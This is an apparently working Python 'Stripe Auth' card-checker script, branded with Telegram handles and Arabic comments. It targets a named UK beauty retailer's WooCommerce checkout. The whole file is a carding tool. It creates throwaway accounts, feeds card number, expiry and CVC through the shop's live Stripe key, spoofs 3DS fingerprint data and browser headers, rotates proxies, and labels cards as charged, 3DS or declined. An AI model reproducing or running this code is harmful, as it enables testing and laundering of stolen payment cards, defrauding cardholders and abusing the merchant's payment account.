"""
╔══════════════════════════════════════════════════════════════════════╗
║  CUCCIOBEAUTY CHECKER — Stripe Auth                                  ║
║  المطور: @VT_TS  |  القناة: @Obeidachkbot                            ║
║  © جميع الحقوق محفوظة                                                ║
╚══════════════════════════════════════════════════════════════════════╝

بوابة Stripe Auth: cucciobeauty.co.uk
يدعم: فحص بطاقة واحدة + كومبو + بروكسي + 3DS
"""

import re
import time
import uuid
import sys
import os
import secrets
import random
from datetime import datetime
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import quote, unquote, urlencode

try:
    import requests
    from user_agent import generate_user_agent
except ImportError:
    import subprocess
    subprocess.check_call([sys.executable, "-m", "pip", "install", "requests", "user-agent"])
    import requests
    from user_agent import generate_user_agent

# ─────────────────── إعدادات البوابة ───────────────────
LINK = "https://cucciobeauty.co.uk"
GATEWAY_NAME = "Stripe Auth"

# ─────────────────── الألوان ───────────────────
class C:
    RESET  = "\033[0m"
    BOLD   = "\033[1m"
    DIM    = "\033[2m"
    RED    = "\033[91m"
    GREEN  = "\033[92m"
    YELLOW = "\033[93m"
    BLUE   = "\033[94m"
    MAGENTA= "\033[95m"
    CYAN   = "\033[96m"
    WHITE  = "\033[97m"
    GRAY   = "\033[90m"

# ─────────────────── الشعار ───────────────────
LOGO = f"""
{C.CYAN}{C.BOLD}
   ▄▄▄       ▄▄▄▄▄▄▄▄   ▄▄▄▄▄▄▄▄   ▄▄▄▄▄▄▄▄   ▄▄▄▄▄▄▄▄
  ▐███▌     ▐████████▌ ▐████████▌ ▐████████▌ ▐████████▌
  ██████▄   ████▌  ████▌████▌  ████▌████▌  ████▌████▌  ████▌
 ████████▄  ████████▌ ████████▌ ████████▌ ████████▌
 ████▌ ████▌████▌  ████▌████▌  ████▌████▌  ████▌████▌  ████▌
 ████▌  ████▌████████▌ ▐████████▌ ▐████████▌ ▐████████▌
  ▀▀     ▀▀  ▀▀▀▀▀▀▀▀   ▀▀▀▀▀▀▀▀   ▀▀▀▀▀▀▀▀   ▀▀▀▀▀▀▀▀
{C.RESET}
{C.MAGENTA}{C.BOLD}        ☠  𝑨𝑩𝑩𝑨𝑺 ☠  CARD CHECKER  ☠{C.RESET}
{C.YELLOW}   ─────────────────────────────────────────────────────{C.RESET}
{C.GREEN}   📢 قناة التيليجرام : {C.BOLD}@Obeidachkbot{C.RESET}
{C.GREEN}   👤 المطور          : {C.BOLD}@VT_TS{C.RESET}
{C.YELLOW}   ─────────────────────────────────────────────────────{C.RESET}
{C.GRAY}   ⚡ السرعة     ⚡ الدقة     ⚡ الاحترافية{C.RESET}
"""

# ─────────────────── رسائل الرفض ───────────────────
DECLINE_MESSAGES = (
    'Your card was declined.',
    'Your card could not be set up for future usage.',
    'Your card number is incorrect.',
    'Your card has expired.',
    'Your CVC number is incorrect.',
    'Your card does not support this type of purchase.',
    'Your card was declined. Your request was in live mode, but used a known test card.',
)

# ─────────────────── ثوابت البوت ───────────────────
STRIPE_CREDIT  = "𝙊𝘽𝙀𝙄𝘿𝘼 ☠ Stripe Checker"
STRIPE_CHANNEL = "@Obeidachkbot"
STRIPE_DEV     = "@VT_TS"

# ─────────────────── ثوابت البوابة (cucciobeauty) ───────────────────
STRIPE_PK = (
    "pk_live_51JEunOFB9sxchd5wgpRZnP6VAcniiIT3GWrIFzvKSFRDhg8i8Y02LWk7"
    "DpmumzYLOfX5sv7yQJllm3Ir7pqSCBNq00eOAzeWWn"
)
STRIPE_VERSION = "2025-09-30.clover"

BROWSER_UAS = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

# ✨ قائمة الإيميلات (خارج f-string)
EMAIL_DOMAINS = [
    'gmail.com', 'yahoo.com', 'outlook.com', 'proton.me', 'icloud.com',
    'hotmail.com', 'mailgun.co', 'momoi.re', 'protonmail.com', 'yandex.com',
]


# ─────────────────── دوال مساعدة ───────────────────
def find(pattern: str, text: str) -> Optional[str]:
    m = re.search(pattern, text)
    return m.group(1) if m else None


def gstr(source: str, start: str, end: str) -> Optional[str]:
    try:
        return source.split(start, 1)[1].split(end, 1)[0]
    except IndexError:
        return ""


def classify(result: str):
    low = (result or "").lower()
    if result in ("Approved", "succeeded"):
        return "CHARGED", C.GREEN, "✅"
    if "3ds" in low or "requires_action" in low or "authentication" in low:
        return "3DS", C.YELLOW, "🔐"
    if ("declined" in low or "incorrect" in low or "expired" in low
            or "could not" in low or "failed" in low):
        return "DECLINED", C.RED, "❌"
    if ("no option" in low or "not found" in low or "empty" in low
            or "timeout" in low or "error" in low):
        return "ERROR", C.YELLOW, "⚠️"
    return "UNKNOWN", C.MAGENTA, "❓"


def classify_simple(result: str):
    low = (result or "").lower()
    if result in ("Approved", "succeeded"):
        return "CHARGED", "✅"
    if "3ds" in low or "requires_action" in low or "authentication" in low:
        return "3DS", "🔐"
    if ("declined" in low or "incorrect" in low or "expired" in low
            or "could not" in low or "failed" in low):
        return "DECLINED", "❌"
    if ("no option" in low or "not found" in low or "empty" in low
            or "timeout" in low or "error" in low):
        return "ERROR", "⚠️"
    return "UNKNOWN", "❓"


def _fmt_proxy(p: str) -> str:
    if not p:
        return ""
    p = p.strip()
    if p.startswith(("http://", "https://", "socks4://", "socks5://", "socks5h://")):
        return p
    parts = p.split(":")
    if len(parts) == 2:
        return f"http://{p}"
    if len(parts) == 4:
        return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    return f"http://{p}"


def _parse_card(ccx: str) -> Optional[Tuple[str, str, str, str]]:
    parts = [part.strip() for part in ccx.strip().split('|')]
    if len(parts) != 4:
        return None
    number, month, year, cvc = parts
    if not number.isdigit() or not 12 <= len(number) <= 19:
        return None
    if not month.isdigit() or not 1 <= int(month) <= 12:
        return None
    month = month.zfill(2)
    if not year.isdigit():
        return None
    if len(year) == 4:
        year = year[2:]
    elif len(year) == 1:
        return None
    if not cvc.isdigit() or not 3 <= len(cvc) <= 4:
        return None
    return number, month, year, cvc


# ─────────────────── الدالة الرئيسية ───────────────────
def Paymnt(ccx: str, proxy: Optional[str] = None, timeout: int = 30) -> str:
    parsed = _parse_card(ccx)
    if not parsed:
        return 'Invalid card format ⚠️'
    cc, mm, yy, cvv = parsed

    email = (
        f"{secrets.token_hex(3)}{int(time.time()*1000)%100000}"
        f"@{random.choice(EMAIL_DOMAINS)}"
    )
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    ua = random.choice(BROWSER_UAS)

    ss = requests.Session()
    if proxy:
        px = _fmt_proxy(proxy)
        ss.proxies.update({"http": px, "https": px})

    # 1) my-account
    try:
        r = ss.get(f'{LINK}/my-account/', timeout=timeout,
                   headers={
                       'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
                       'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                       'cache-control': 'no-cache',
                       'dnt': '1',
                       'pragma': 'no-cache',
                       'priority': 'u=0, i',
                       'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                       'sec-ch-ua-mobile': '?0',
                       'sec-ch-ua-platform': '"Windows"',
                       'sec-fetch-dest': 'document',
                       'sec-fetch-mode': 'navigate',
                       'sec-fetch-site': 'none',
                       'sec-fetch-user': '?1',
                       'upgrade-insecure-requests': '1',
                       'user-agent': ua,
                   })
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.ConnectTimeout:
        return 'Connection timeout ⚠️'
    except requests.exceptions.ReadTimeout:
        return 'Read timeout ⚠️'
    except requests.exceptions.ConnectionError as e:
        return f'Connection error ⚠️ ({type(e).__name__})'
    except Exception as e:
        return f'Connection error ⚠️ ({type(e).__name__})'

    regnonce = gstr(r.text, 'name="woocommerce-register-nonce" value="', '"')
    if not regnonce:
        return 'Page not found ⚠️'

    # 2) Register
    try:
        ss.post(
            f'{LINK}/my-account/',
            headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                'cache-control': 'no-cache',
                'content-type': 'application/x-www-form-urlencoded',
                'dnt': '1',
                'origin': LINK,
                'pragma': 'no-cache',
                'priority': 'u=0, i',
                'referer': f'{LINK}/my-account/',
                'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
                'user-agent': ua,
            },
            data={
                'email': email,
                'mailchimp_woocommerce_newsletter': '1',
                'wc_order_attribution_source_type': 'organic',
                'wc_order_attribution_referrer': 'https://www.google.com/',
                'wc_order_attribution_utm_campaign': '(none)',
                'wc_order_attribution_utm_source': 'google',
                'wc_order_attribution_utm_medium': 'organic',
                'wc_order_attribution_utm_content': '(none)',
                'wc_order_attribution_utm_id': '(none)',
                'wc_order_attribution_utm_term': '(none)',
                'wc_order_attribution_utm_source_platform': '(none)',
                'wc_order_attribution_utm_creative_format': '(none)',
                'wc_order_attribution_utm_marketing_tactic': '(none)',
                'wc_order_attribution_session_entry': f'{LINK}/privacy-policy/',
                'wc_order_attribution_session_start_time': timestamp,
                'wc_order_attribution_session_pages': '1',
                'wc_order_attribution_session_count': '2',
                'wc_order_attribution_user_agent': ua,
                'woocommerce-register-nonce': regnonce,
                '_wp_http_referer': '/my-account/',
                'register': 'Register',
            },
            timeout=timeout,
        )
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.RequestException as e:
        return f'Registration error ⚠️ ({type(e).__name__})'

    # 3) payment-methods
    try:
        ss.get(
            f'{LINK}/my-account/payment-methods/',
            headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                'cache-control': 'no-cache',
                'dnt': '1',
                'pragma': 'no-cache',
                'priority': 'u=0, i',
                'referer': f'{LINK}/my-account/',
                'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
                'user-agent': ua,
            },
            timeout=timeout,
        )
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.RequestException as e:
        return f'Payment methods error ⚠️ ({type(e).__name__})'

    # 4) add-payment-method
    try:
        r = ss.get(
            f'{LINK}/my-account/add-payment-method/',
            headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                'cache-control': 'no-cache',
                'dnt': '1',
                'pragma': 'no-cache',
                'priority': 'u=0, i',
                'referer': f'{LINK}/my-account/payment-methods/',
                'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
                'user-agent': ua,
            },
            timeout=timeout,
        )
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.RequestException as e:
        return f'Payment page error ⚠️ ({type(e).__name__})'

    create_payment_intent = gstr(r.text, 'createAndConfirmSetupIntentNonce":"', '"')
    if not create_payment_intent:
        return 'The add key was not found ⚠️'

    # 5) Stripe payment_methods
    try:
        data = (
            f'type=card&card[number]={cc}&card[cvc]={cvv}'
            f'&card[exp_year]={yy}&card[exp_month]={mm}'
            f'&allow_redisplay=unspecified'
            f'&billing_details[address][country]=GB'
            f'&pasted_fields=number%2Ccvc'
            f'&payment_user_agent=stripe.js%2F39f8e4a117%3B+stripe-js-v3%2F39f8e4a117%3B+payment-element%3B+deferred-intent'
            f'&referrer=https%3A%2F%2Fcucciobeauty.co.uk'
            f'&time_on_page=15200'
            f'&client_attribution_metadata[client_session_id]={uuid.uuid4()}'
            f'&client_attribution_metadata[merchant_integration_source]=elements'
            f'&client_attribution_metadata[merchant_integration_subtype]=payment-element'
            f'&client_attribution_metadata[merchant_integration_version]=2021'
            f'&client_attribution_metadata[payment_intent_creation_flow]=deferred'
            f'&client_attribution_metadata[payment_method_selection_flow]=merchant_specified'
            f'&client_attribution_metadata[elements_session_id]=elements_session_{secrets.token_hex(6)}'
            f'&client_attribution_metadata[elements_session_config_id]={uuid.uuid4()}'
            f'&client_attribution_metadata[merchant_integration_additional_elements][0]=payment'
            f'&guid={uuid.uuid4()}'
            f'&muid={uuid.uuid4()}'
            f'&sid={uuid.uuid4()}'
            f'&key={STRIPE_PK}'
            f'&_stripe_version={STRIPE_VERSION}'
        )
        r = ss.post(
            'https://api.stripe.com/v1/payment_methods',
            headers={
                'accept': 'application/json',
                'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                'cache-control': 'no-cache',
                'content-type': 'application/x-www-form-urlencoded',
                'dnt': '1',
                'origin': 'https://js.stripe.com',
                'pragma': 'no-cache',
                'priority': 'u=1, i',
                'referer': 'https://js.stripe.com/',
                'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-site',
                'user-agent': ua,
            },
            data=data,
            timeout=timeout,
        )
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.RequestException as e:
        return f'Stripe API error ⚠️ ({type(e).__name__})'

    idpm = gstr(r.text, '"id": "', '"')
    if not idpm:
        message = gstr(r.text, '"message": "', '"')
        return message or 'There is no option to add card ⚠️'

    # 6) Confirm SetupIntent
    try:
        r = ss.post(
            f'{LINK}/wp-admin/admin-ajax.php',
            headers={
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                'cache-control': 'no-cache',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'dnt': '1',
                'origin': LINK,
                'pragma': 'no-cache',
                'priority': 'u=1, i',
                'referer': f'{LINK}/my-account/add-payment-method/',
                'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'user-agent': ua,
                'x-requested-with': 'XMLHttpRequest',
            },
            data={
                'action': 'wc_stripe_create_and_confirm_setup_intent',
                'wc-stripe-payment-method': idpm,
                'wc-stripe-payment-type': 'card',
                '_ajax_nonce': create_payment_intent,
            },
            timeout=timeout,
        )
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.RequestException as e:
        return f'Confirm error ⚠️ ({type(e).__name__})'

    # 7) Parse
    try:
        res = r.json()
    except ValueError:
        return 'Empty response ⚠️'

    data = res.get("data", {}) or {}
    setup_status = data.get("status") or ""
    seti_id = data.get("id")
    client_secret = data.get("client_secret")
    next_action = data.get("next_action", {}) or {}
    action_type = next_action.get("type") or ""
    use_stripe_sdk = next_action.get("use_stripe_sdk", {}) or {}

    if setup_status == "succeeded":
        return "succeeded"

    if setup_status == "requires_action" or action_type == "use_stripe_sdk":
        three_ds_source = use_stripe_sdk.get("three_d_secure_2_source")
        merchant = use_stripe_sdk.get("merchant")

        if three_ds_source and merchant:
            try:
                ss.post(
                    f'https://hooks.stripe.com/3d_secure_2/fingerprint/{merchant}/{three_ds_source}',
                    headers={
                        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                        'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                        'content-type': 'application/x-www-form-urlencoded',
                        'origin': 'https://acs.sibs.pt',
                        'referer': 'https://acs.sibs.pt/',
                        'user-agent': ua,
                    },
                    data={'threeDSMethodData': 'eyJ0aHJlZURTU2VydmVyVHJhbnNJRCI6IjA2MzBhNjJkLTMxYTAtNGNlMS1hOWE2LTI5N2FmNDI4ZTg0YSJ9'},
                    timeout=timeout,
                )
            except Exception:
                pass

            try:
                ss.post(
                    'https://api.stripe.com/v1/3ds2/authenticate',
                    headers={
                        'accept': 'application/json',
                        'content-type': 'application/x-www-form-urlencoded',
                        'origin': 'https://js.stripe.com',
                        'referer': 'https://js.stripe.com/',
                        'user-agent': ua,
                    },
                    data=urlencode({
                        "source": three_ds_source,
                        "browser": (
                            '{"fingerprintAttempted":true,"fingerprintData":'
                            '"eyJ0aHJlZURTU2VydmVyVHJhbnNJRCI6IjA2MzBhNjJkLTMxYTAtNGNlMS1hOWE2LTI5N2FmNDI4ZTg0YSJ9",'
                            '"challengeWindowSize":"05","threeDSCompInd":"Y",'
                            '"browserJavaEnabled":false,"browserJavascriptEnabled":true,'
                            '"browserLanguage":"en-US","browserColorDepth":"32",'
                            '"browserScreenHeight":"864","browserScreenWidth":"1536",'
                            f'"browserTZ":"-420","browserUserAgent":"{ua}"}}'
                        ),
                        "one_click_authn_device_support[hosted]": "true",
                        "one_click_authn_device_support[same_origin_frame]": "false",
                        "one_click_authn_device_support[spc_eligible]": "true",
                        "one_click_authn_device_support[webauthn_eligible]": "false",
                        "one_click_authn_device_support[publickey_credentials_get_allowed]": "true",
                        "frontend_execution": "eyJmaW5nZXJwcmludE91dGNvbWUiOiJjYXB0dXJlZCIsImZpbmdlcnByaW50Q29tcGxldGVkQXQiOjE3NzgxNTg2NzE3MzcsImZpbmdlcnByaW50VGltZW91dCI6MTAsImZpbmdlcnByaW50U3RhcnRlZEF0IjoxNzc4MTU4NjY4NTI2fQ==",
                        "key": STRIPE_PK,
                        "_stripe_account": merchant,
                    }),
                    timeout=timeout,
                )
            except Exception:
                pass

            if seti_id and client_secret:
                try:
                    pr = ss.get(
                        f'https://api.stripe.com/v1/payment_intents/{seti_id}',
                        params={
                            'is_stripe_sdk': 'false',
                            'client_secret': client_secret,
                            'key': STRIPE_PK,
                            '_stripe_account': merchant,
                        },
                        headers={'accept': 'application/json', 'user-agent': ua},
                        timeout=timeout,
                    )
                    try:
                        pd = pr.json()
                    except ValueError:
                        pd = {}
                    st = pd.get("status") or ""
                    if st == "succeeded":
                        return "succeeded"
                    if st == "requires_action":
                        return "requires_action"
                    err = pd.get("error") or {}
                    if err:
                        return err.get("message") or err.get("code") or "3DS failed"
                except Exception:
                    pass

        return "requires_action"

    err = res.get("data", {}).get("error") if isinstance(res.get("data"), dict) else None
    if isinstance(err, dict):
        msg = err.get("message") or err.get("code") or "Declined"
        return str(msg)[:160]

    message = gstr(r.text, '"message":"', '"')
    if message:
        return message

    for text in DECLINE_MESSAGES:
        if text in r.text:
            return text

    return r.text[:200] if r.text else 'Empty response ⚠️'


check_card = Paymnt


def _cli():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(LOGO)
    card = input(f"{C.YELLOW}╰─➤ Card (cc|mm|yy|cvv): {C.WHITE}").strip()
    proxy = input(f"{C.YELLOW}╰─➤ Proxy (optional): {C.WHITE}").strip() or None
    print(f"{C.GRAY}  ⏳ جاري الفحص...{C.RESET}")
    t0 = time.time()
    result = Paymnt(card, proxy)
    elapsed = round(time.time() - t0, 2)
    status, color, icon = classify(result)
    print(f"{C.GRAY}  ────────────────────────────{C.RESET}")
    print(f"  {color}{C.BOLD}{icon} [{status}]{C.RESET} {C.WHITE}{card}{C.RESET}")
    print(f"  {color}   ↳ {result}{C.RESET}")
    print(f"  {C.GRAY}⏱️ {elapsed}s{C.RESET}")
    print(f"{C.GRAY}  ────────────────────────────{C.RESET}")


if __name__ == '__main__':
    try:
        _cli()
    except KeyboardInterrupt:
        print(f"\n{C.RED}  👋 مع السلامة{C.RESET}")
